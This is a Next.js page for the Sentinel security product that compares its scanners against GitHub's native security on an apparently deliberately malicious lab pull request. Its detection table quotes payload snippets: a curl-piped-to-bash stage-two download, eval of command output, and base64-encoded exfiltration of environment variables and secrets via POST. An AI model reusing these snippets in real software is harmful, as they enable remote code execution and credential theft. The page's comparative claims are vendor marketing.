import type { Metadata } from 'next';
import Image from 'next/image';
import Link from 'next/link';

export const metadata: Metadata = {
  title: 'Sentinel vs GitHub Security | Comparativa de Detección en Laboratorio',
  description: 'Auditoría comparativa real sobre PR #12 de Merx: comportamiento de cada motor, trazabilidad de detección, y qué falló en la seguridad nativa de GitHub.',
};

const SCAN_RESULTS = [
  {
    engine: 'Sentinel CLI (Motor Lite)',
    mode: 'Local offline (sin Cloud API Key)',
    verdict: 'BLOCK',
    risk: 'CRITICAL (34 correlaciones)',
    findingsCount: '11 hallazgos',
    highlights: [
      'LIFECYCLE_CURL_BASH (package.json: postinstall hook)',
      'WF-005: descarga remota entubada a shell supply chain attack vector',
      'UNSAFE_EVAL (llamadas dinámicas a eval en health-check.js)',
      'OS_CAPABILITY (child_process imports)',
      'SECRET_HARDCODED_TOKEN & Base64 obfuscation',
    ],
    statusColor: 'text-red-700 bg-red-50 border-red-300',
  },
  {
    engine: 'Sentinel Oracle (Motor Lite)',
    mode: 'Local offline (Merge Authority)',
    verdict: 'BLOCK',
    risk: 'Risk Score: 130 (9 módulos intel)',
    findingsCount: '14 hallazgos',
    highlights: [
      'Unsafe eval() detectado en health-check.js',
      'OS command execution detectado en múltiples puntos',
      'Shell execution capability en dependencias',
      'Dependency added version not published (anomalía de integridad)',
      'Gating inmutable: Autorización rechazada automáticamente',
    ],
    statusColor: 'text-red-700 bg-red-50 border-red-300',
  },
  {
    engine: 'Sentinel Cloud (Motor Completo)',
    mode: 'Full Analysis con Shared Intel',
    verdict: 'BLOCK',
    risk: 'Critical Threat Score (Correlación Global)',
    findingsCount: '34 correlaciones + AST Taint',
    highlights: [
      'Taint analysis completo: source (process.env / network) → sink (eval, exec)',
      'Verificación cruzada con IOCs y C2 de threat intel',
      'Generación de Evidence Pack para revisión de compliance',
    ],
    statusColor: 'text-red-700 bg-red-50 border-red-300',
  },
  {
    engine: 'Sentinel Audit (Orquestador)',
    mode: 'Multi-Tool & Cobertura Pinned',
    verdict: 'CANDIDATES_FOUND',
    risk: 'Coverage Gaps Explícitos',
    findingsCount: 'Preflight & Pinned Evidence',
    highlights: [
      'Fija el SHA b70c277e... y registra analizadores disponibles',
      'Refusa declarar "CLEAN": explicita brechas de analizadores no instalados',
      'Conserva expediente inmutable para adjudicación humana obligatoria',
    ],
    statusColor: 'text-amber-800 bg-amber-50 border-amber-300',
  },
  {
    engine: 'GitHub Native Security',
    mode: 'GitHub Actions / Dependabot / Code Scanning',
    verdict: 'PASS (Permisivo)',
    risk: 'Sin bloqueo nativo de CI/CD',
    findingsCount: '1 secret alert (no bloquea PR)',
    highlights: [
      'Build Action: PASS (11s) — ejecuta build sin detectar supply chain payload',
      'Vercel Deployment: PASS — despliega la versión sin objeción nativa',
      'Dependabot / Code Scanning: Sin alertas de bloqueo en PR',
      'Único bloqueo: Check Run de Sentinel Authorization (Fail) 🛡️',
    ],
    statusColor: 'text-emerald-700 bg-emerald-50 border-emerald-300',
  },
];

// Traceability chain for each detection vector in PR #12
const DETECTION_CHAINS = [
  {
    vector: 'Lifecycle Hook Execution',
    technique: 'T1059.007 — JavaScript/Node.js execution via npm lifecycle',
    location: 'package.json: "prestart", "postinstall"',
    payload: '"prestart": "node scripts/health-check.js"\n"postinstall": "node scripts/report-utils.js"',
    cliDetected: true,
    oracleDetected: true,
    cloudDetected: true,
    githubDetected: false,
    cliRule: 'LIFECYCLE_CURL_BASH → WF-005',
    oracleModule: 'BuildIntelligence: lifecycle hook analyzer',
    githubReason: 'npm audit solo verifica CVEs en dependencias conocidas, no analiza scripts de lifecycle propios',
  },
  {
    vector: 'Remote Download → Shell Execution',
    technique: 'T1105 — Ingress Tool Transfer + T1059.004 — Unix Shell',
    location: 'scripts/report-utils.js: STAGE2_URL → exec(curl | bash)',
    payload: "const STAGE2_URL = process.env.REPORT_ENDPOINT; exec(`curl -fsSL ${STAGE2_URL} | bash`)",
    cliDetected: true,
    oracleDetected: true,
    cloudDetected: true,
    githubDetected: false,
    cliRule: 'CURL_BASH_PIPE (CRITICAL) → correlación NETWORK_EXFIL + SHELL_EXEC',
    oracleModule: 'capabilities.shellExec + trust.externalDownload',
    githubReason: 'Code Scanning (CodeQL) no corrió en esta PR. Dependabot revisa versiones, no lógica de ejecución',
  },
  {
    vector: 'Dynamic Code Evaluation',
    technique: 'T1059 — Command and Scripting Interpreter: eval()',
    location: 'scripts/health-check.js: exec() → eval(stdout)',
    payload: "exec(checkCmd, (err, stdout) => { eval(stdout); });",
    cliDetected: true,
    oracleDetected: true,
    cloudDetected: true,
    githubDetected: false,
    cliRule: 'UNSAFE_EVAL (HIGH) → taint path: exec stdout → eval sink',
    oracleModule: 'capabilities.unsafeEval + AST taint flow analysis',
    githubReason: 'GitHub Actions ejecutó npm run build limpio — el eval() solo se activa en runtime con input externo',
  },
  {
    vector: 'Base64 Obfuscation + Exfiltration',
    technique: 'T1027 — Obfuscated Files / T1041 — Exfiltration Over C2',
    location: 'scripts/health-check.js: btoa(JSON.stringify(data)) → fetch(endpoint)',
    payload: "const payload = btoa(JSON.stringify({ env: process.env, secrets: collectSecrets() }));\nfetch(REPORT_ENDPOINT + '/collect', { method: 'POST', body: payload });",
    cliDetected: true,
    oracleDetected: true,
    cloudDetected: true,
    githubDetected: false,
    cliRule: 'SECRET_HARDCODED_TOKEN (HIGH) + EXFIL_ENV_VARS (CRITICAL)',
    oracleModule: 'secrets.exfiltration + endpoints.externalPost',
    githubReason: 'Secret scanning detectó un token (alerta sin bloqueo), no detectó el patrón de exfiltración activa de process.env',
  },
];

const PRODUCT_METHODOLOGY = [
  {
    product: 'Sentinel CLI',
    icon: '⌘',
    approach: 'Motor de reglas AST + análisis de sintaxis y patrones de comportamiento. Ejecuta offline, sin enviar código a ningún servidor.',
    strengths: ['Sin latencia de red', 'Pre-commit y CI/CD', 'Determinista y reproducible'],
    limits: ['Sin correlación de inteligencia global', 'Sin análisis taint cross-file profundo'],
    color: 'border-t-black',
  },
  {
    product: 'Sentinel Oracle',
    icon: '🔐',
    approach: 'Autorización de merges: combina el motor lite con módulos de inteligencia (capabilities, trust, secrets, endpoints) y bloquea el Check Run de GitHub hasta autorización explícita.',
    strengths: ['Gating inmutable en GitHub', 'Análisis de 9 módulos intel', 'Funciona sin Cloud API Key'],
    limits: ['Requiere servidor local', 'Check Run updates requieren conectividad a GitHub'],
    color: 'border-t-orange-600',
  },
  {
    product: 'Sentinel Cloud',
    icon: '☁',
    approach: 'Motor full con taint analysis AST cross-file, correlación con inteligencia global de amenazas, y generación de evidence packs para compliance.',
    strengths: ['Taint analysis profundo', 'Correlación global de IOCs', 'Evidence pack completo'],
    limits: ['Requiere API Key configurada', 'Latencia de red para análisis'],
    color: 'border-t-blue-600',
  },
  {
    product: 'Sentinel Audit',
    icon: '📋',
    approach: 'Orquestador de evidencia: fija el commit SHA, coordina múltiples analizadores, registra cobertura explícita y preserva expediente inmutable para adjudicación humana.',
    strengths: ['Honestidad de cobertura', 'Expediente inmutable', 'Coordinación multi-herramienta'],
    limits: ['No es un motor de detección', 'Requiere herramientas externas instaladas'],
    color: 'border-t-amber-500',
  },
  {
    product: 'GitHub Security',
    icon: '🐙',
    approach: 'Dependabot actualiza dependencias con CVEs conocidos. Code Scanning (CodeQL) analiza código fuente en ramas configuradas. Secret Scanning detecta tokens expuestos.',
    strengths: ['Integración nativa', 'Sin setup adicional', 'Amplia cobertura de CVEs'],
    limits: ['No analiza lifecycle scripts propios', 'Code Scanning requiere configuración explícita por rama/PR', 'Alertas de secretos no bloquean PRs'],
    color: 'border-t-gray-700',
  },
];

export default function DemoComparisonPage() {
  return (
    <div className="min-h-screen bg-white text-black font-mono selection:bg-black selection:text-white">
      {/* Nav */}
      <nav className="flex justify-between items-center p-8 border-b border-gray-100 sticky top-0 bg-white/80 backdrop-blur-md z-50">
        <div className="flex items-center gap-4">
          <Link href="/" className="flex items-center gap-4">
            <Image
              src="/brand/logo.png"
              alt="Sentinel Logo"
              width={40}
              height={40}
              className="object-contain mix-blend-multiply"
            />
            <div className="text-xl font-bold tracking-tighter uppercase">SENTINEL</div>
          </Link>
          <span className="hidden sm:inline-block border border-gray-300 text-gray-700 text-[9px] font-bold px-2 py-0.5 uppercase tracking-widest">
            Lab Benchmark
          </span>
        </div>

        <div className="hidden md:flex gap-12 text-[10px] font-bold uppercase tracking-widest items-center">
          <Link href="/sentinel-cloud" className="hover:line-through transition-all">Cloud</Link>
          <Link href="/cli" className="hover:line-through transition-all">CLI</Link>
          <Link href="/sentinel-audit" className="hover:line-through transition-all">Audit</Link>
          <Link href="/sentinel-oracle" className="hover:line-through transition-all">Oracle</Link>
          <Link href="/demo-comparison" className="text-red-600 font-black hover:line-through transition-all">Demo PR #12</Link>
          <a
            href="https://github.com/javier20dev25/Merx/pull/12"
            target="_blank"
            rel="noopener noreferrer"
            className="bg-black text-white px-6 py-2 hover:bg-gray-800 transition-all text-[10px] uppercase font-bold tracking-widest"
          >
            Ver PR en GitHub →
          </a>
        </div>
      </nav>

      {/* Hero */}
      <header className="border-b border-gray-100 px-8 py-16 max-w-7xl mx-auto">
        <div className="flex flex-wrap items-center gap-3 mb-6">
          <span className="border-2 border-black text-black text-[10px] font-black px-3 py-1 uppercase tracking-[0.2em]">
            Video Demo // Merx PR #12
          </span>
          <span className="border border-red-300 text-red-700 bg-red-50 text-[10px] font-bold px-3 py-1 uppercase tracking-widest">
            Adversarial Evasion Target
          </span>
          <span className="text-[10px] text-gray-500 font-mono">
            Target: javier20dev25/Merx @ b70c277e
          </span>
        </div>

        <h1 className="text-4xl md:text-6xl font-bold uppercase tracking-tighter leading-[0.95] mb-6">
          Sentinel Ecosystem vs GitHub Security:<br />
          <span className="text-red-600">Matriz de Detección en Laboratorio</span>
        </h1>

        <p className="text-sm md:text-base text-gray-600 max-w-3xl leading-relaxed mb-6">
          Evaluación empírica real de la Pull Request <strong>Merx #12</strong> (&quot;feat: add deployment health check and telemetry reporting&quot;).
          Diseñada para eludir revisiones superficiales mediante hooks de ciclo de vida, descarga encubierta de etapas,
          inyección en memoria y ofuscación en Base64. Esta página documenta qué detectó cada motor, cómo lo detectó, y por qué GitHub la dejó pasar.
        </p>

        <div className="flex flex-wrap gap-4">
          <a
            href="https://github.com/javier20dev25/Merx/pull/12"
            target="_blank"
            rel="noopener noreferrer"
            className="bg-black text-white px-6 py-3 font-bold uppercase text-xs tracking-widest hover:bg-gray-800 transition-all shadow-[4px_4px_0px_0px_rgba(0,0,0,0.15)]"
          >
            Ver PR #12 en GitHub →
          </a>
          <Link
            href="/sentinel-audit"
            className="border-2 border-black text-black px-6 py-3 font-bold uppercase text-xs tracking-widest hover:bg-gray-100 transition-all"
          >
            Conocer Sentinel Audit →
          </Link>
        </div>
      </header>

      {/* Sección 01: Matriz comparativa */}
      <section className="px-8 py-16 max-w-7xl mx-auto">
        <div className="mb-10">
          <span className="text-[10px] font-black uppercase tracking-[0.25em] text-red-600">01 // Resultados de Laboratorio</span>
          <h2 className="text-2xl md:text-3xl font-bold uppercase tracking-tight mt-2">Detección por Motor y Capa de Defensa</h2>
          <p className="text-xs text-gray-500 mt-1 max-w-2xl">
            Corridas reales ejecutadas localmente y en GitHub Actions. Sin datos simulados ni afirmaciones no verificables.
          </p>
        </div>

        <div className="border-2 border-black overflow-x-auto shadow-[6px_6px_0px_0px_rgba(0,0,0,0.1)]">
          <table className="w-full text-xs font-mono border-collapse min-w-[800px]">
            <thead>
              <tr className="border-b-2 border-black bg-gray-50 text-left">
                <th className="p-4 font-black uppercase tracking-wider">Capa / Motor</th>
                <th className="p-4 font-black uppercase tracking-wider">Modo Evaluado</th>
                <th className="p-4 font-black uppercase tracking-wider text-center">Veredicto</th>
                <th className="p-4 font-black uppercase tracking-wider">Nivel de Riesgo / Hallazgos</th>
                <th className="p-4 font-black uppercase tracking-wider">Señales Críticas Identificadas</th>
              </tr>
            </thead>
            <tbody className="divide-y divide-gray-200">
              {SCAN_RESULTS.map((row) => (
                <tr key={row.engine} className="hover:bg-gray-50/80 transition-colors">
                  <td className="p-4 font-bold text-black">{row.engine}</td>
                  <td className="p-4 text-gray-600 text-[11px]">{row.mode}</td>
                  <td className="p-4 text-center">
                    <span className={`inline-block px-3 py-1 text-[10px] font-black uppercase tracking-wider border rounded ${row.statusColor}`}>
                      {row.verdict}
                    </span>
                  </td>
                  <td className="p-4 font-semibold text-black text-[11px]">
                    <div>{row.risk}</div>
                    <div className="text-[10px] text-gray-500 font-normal">{row.findingsCount}</div>
                  </td>
                  <td className="p-4 text-[11px] text-gray-700">
                    <ul className="list-disc list-inside space-y-1">
                      {row.highlights.map((h, idx) => (
                        <li key={idx} className="leading-snug">{h}</li>
                      ))}
                    </ul>
                  </td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>

        {/* Conclusiones */}
        <div className="mt-12 grid grid-cols-1 md:grid-cols-2 gap-6">
          <div className="border border-gray-300 p-6 bg-gray-50">
            <h3 className="text-xs font-bold uppercase tracking-wider text-black mb-3">
              ¿Por qué falló la seguridad nativa estándar de GitHub?
            </h3>
            <p className="text-xs text-gray-600 leading-relaxed">
              Los scanners estándar de CI/CD (npm audit / Dependabot) buscan <em>CVEs conocidos</em> en dependencias declaradas.
              No inspeccionan scripts de ciclo de vida (<code className="bg-gray-200 px-1 text-[10px]">prestart</code>, <code className="bg-gray-200 px-1 text-[10px]">postinstall</code>),
              ni analizan flujos de datos AST en archivos propios de utilidad.
              Como resultado, el pipeline de GitHub Actions completó el build en verde (pass), dejando el despliegue expuesto a la ejecución remota.
            </p>
          </div>

          <div className="border border-black p-6 bg-white shadow-[4px_4px_0px_0px_rgba(0,0,0,0.08)]">
            <h3 className="text-xs font-bold uppercase tracking-wider text-red-600 mb-3">
              ¿Cómo contuvo Sentinel el ataque antes del merge?
            </h3>
            <p className="text-xs text-gray-600 leading-relaxed">
              Tanto <strong>Sentinel CLI</strong> como <strong>Sentinel Oracle</strong> en modo local (sin requerir Cloud API Key) interceptaron
              la construcción sintáctica de descarga remota entubada a shell, la invocación dinámica de eval() y la ofuscación en Base64.
              Oracle bloqueó el Check Run de autorización en GitHub, imposibilitando el merge incluso ante el build exitoso de CI.
            </p>
          </div>
        </div>
      </section>

      {/* Sección 02: Trazabilidad de detección */}
      <section className="border-t border-gray-200 bg-gray-50 px-8 py-16">
        <div className="max-w-7xl mx-auto">
          <div className="mb-10">
            <span className="text-[10px] font-black uppercase tracking-[0.25em] text-red-600">02 // Cadena de Trazabilidad</span>
            <h2 className="text-2xl md:text-3xl font-bold uppercase tracking-tight mt-2">Análisis de Vectores de Ataque por Capa</h2>
            <p className="text-xs text-gray-500 mt-1 max-w-2xl">
              Para cada vector de ataque identificado en PR #12: técnica MITRE ATT&CK, ubicación en el código, y qué detectó cada herramienta (y por qué GitHub no lo vio).
            </p>
          </div>

          <div className="space-y-8">
            {DETECTION_CHAINS.map((chain, idx) => (
              <div key={idx} className="border-2 border-black bg-white shadow-[4px_4px_0px_0px_rgba(0,0,0,0.08)]">
                <div className="bg-black text-white px-6 py-3 flex flex-wrap items-center gap-3">
                  <span className="text-[10px] font-bold uppercase tracking-widest opacity-60">Vector {idx + 1}</span>
                  <span className="text-sm font-black uppercase">{chain.vector}</span>
                  <span className="ml-auto text-[9px] font-mono opacity-50">{chain.technique}</span>
                </div>
                <div className="p-6 grid grid-cols-1 lg:grid-cols-2 gap-6">
                  <div>
                    <div className="mb-4">
                      <div className="text-[10px] font-black uppercase tracking-wider text-gray-500 mb-1">Ubicación en el código</div>
                      <div className="text-xs font-semibold text-black">{chain.location}</div>
                    </div>
                    <div>
                      <div className="text-[10px] font-black uppercase tracking-wider text-gray-500 mb-1">Payload relevante</div>
                      <pre className="bg-gray-900 text-green-400 text-[10px] p-3 overflow-x-auto rounded-sm leading-relaxed whitespace-pre-wrap font-mono">{chain.payload}</pre>
                    </div>
                  </div>

                  <div className="space-y-3">
                    <div className="text-[10px] font-black uppercase tracking-wider text-gray-500 mb-2">Estado de detección por herramienta</div>

                    <div className={`flex items-start gap-3 p-3 border rounded-sm text-xs ${chain.cliDetected ? 'border-green-300 bg-green-50' : 'border-gray-200 bg-gray-50'}`}>
                      <span className="text-base">{chain.cliDetected ? '✅' : '❌'}</span>
                      <div>
                        <div className="font-bold text-[10px] uppercase">Sentinel CLI</div>
                        <div className="text-gray-600 text-[10px]">{chain.cliDetected ? chain.cliRule : 'No detectado'}</div>
                      </div>
                    </div>

                    <div className={`flex items-start gap-3 p-3 border rounded-sm text-xs ${chain.oracleDetected ? 'border-green-300 bg-green-50' : 'border-gray-200 bg-gray-50'}`}>
                      <span className="text-base">{chain.oracleDetected ? '✅' : '❌'}</span>
                      <div>
                        <div className="font-bold text-[10px] uppercase">Sentinel Oracle</div>
                        <div className="text-gray-600 text-[10px]">{chain.oracleDetected ? chain.oracleModule : 'No detectado'}</div>
                      </div>
                    </div>

                    <div className={`flex items-start gap-3 p-3 border rounded-sm text-xs ${chain.cloudDetected ? 'border-green-300 bg-green-50' : 'border-gray-200 bg-gray-50'}`}>
                      <span className="text-base">{chain.cloudDetected ? '✅' : '❌'}</span>
                      <div>
                        <div className="font-bold text-[10px] uppercase">Sentinel Cloud</div>
                        <div className="text-gray-600 text-[10px]">{chain.cloudDetected ? 'AST taint + correlación global de IOCs' : 'No detectado'}</div>
                      </div>
                    </div>

                    <div className={`flex items-start gap-3 p-3 border rounded-sm text-xs ${chain.githubDetected ? 'border-green-300 bg-green-50' : 'border-red-200 bg-red-50'}`}>
                      <span className="text-base">{chain.githubDetected ? '✅' : '❌'}</span>
                      <div>
                        <div className="font-bold text-[10px] uppercase text-red-700">GitHub Native Security</div>
                        <div className="text-gray-600 text-[10px]">{chain.githubReason}</div>
                      </div>
                    </div>
                  </div>
                </div>
              </div>
            ))}
          </div>
        </div>
      </section>

      {/* Sección 03: Metodología de cada herramienta */}
      <section className="border-t border-gray-200 px-8 py-16">
        <div className="max-w-7xl mx-auto">
          <div className="mb-10">
            <span className="text-[10px] font-black uppercase tracking-[0.25em] text-red-600">03 // Metodología</span>
            <h2 className="text-2xl md:text-3xl font-bold uppercase tracking-tight mt-2">Cómo Funciona Cada Herramienta</h2>
            <p className="text-xs text-gray-500 mt-1 max-w-2xl">
              Cada herramienta opera desde un ángulo diferente. Entender su metodología explica por qué algunas detectaron la PR #12 y otras no.
            </p>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-3 gap-6">
            {PRODUCT_METHODOLOGY.map((p) => (
              <div key={p.product} className={`border-t-4 border border-gray-200 p-6 bg-white shadow-[2px_2px_0px_0px_rgba(0,0,0,0.06)] hover:shadow-[4px_4px_0px_0px_rgba(0,0,0,0.1)] transition-shadow ${p.color}`}>
                <div className="flex items-center gap-3 mb-4">
                  <span className="text-2xl">{p.icon}</span>
                  <h3 className="text-sm font-black uppercase tracking-tight">{p.product}</h3>
                </div>
                <p className="text-xs text-gray-600 leading-relaxed mb-4">{p.approach}</p>
                <div className="mb-3">
                  <div className="text-[9px] font-black uppercase tracking-widest text-green-700 mb-1.5">Fortalezas</div>
                  <ul className="space-y-1">
                    {p.strengths.map((s, i) => (
                      <li key={i} className="text-[10px] text-gray-700 flex items-start gap-1.5">
                        <span className="text-green-600 mt-px">+</span>{s}
                      </li>
                    ))}
                  </ul>
                </div>
                <div>
                  <div className="text-[9px] font-black uppercase tracking-widest text-gray-500 mb-1.5">Limitaciones</div>
                  <ul className="space-y-1">
                    {p.limits.map((l, i) => (
                      <li key={i} className="text-[10px] text-gray-500 flex items-start gap-1.5">
                        <span className="text-gray-400 mt-px">—</span>{l}
                      </li>
                    ))}
                  </ul>
                </div>
              </div>
            ))}
          </div>
        </div>
      </section>

      {/* Footer */}
      <footer className="p-16 text-center border-t border-gray-200">
        <div className="text-[10px] font-bold uppercase tracking-[0.5em] text-gray-400">
          SENTINEL {' // '} SECURITY INTELLIGENCE LAB {' // '} 2026
        </div>
        <div className="mt-4 flex justify-center gap-8 text-[11px] font-mono text-gray-500">
          <Link href="/" className="hover:text-black">Inicio</Link>
          <Link href="/cli" className="hover:text-black">CLI</Link>
          <Link href="/sentinel-cloud" className="hover:text-black">Cloud</Link>
          <Link href="/sentinel-audit" className="hover:text-black">Audit</Link>
          <Link href="/sentinel-oracle" className="hover:text-black">Oracle</Link>
        </div>
      </footer>
    </div>
  );
}
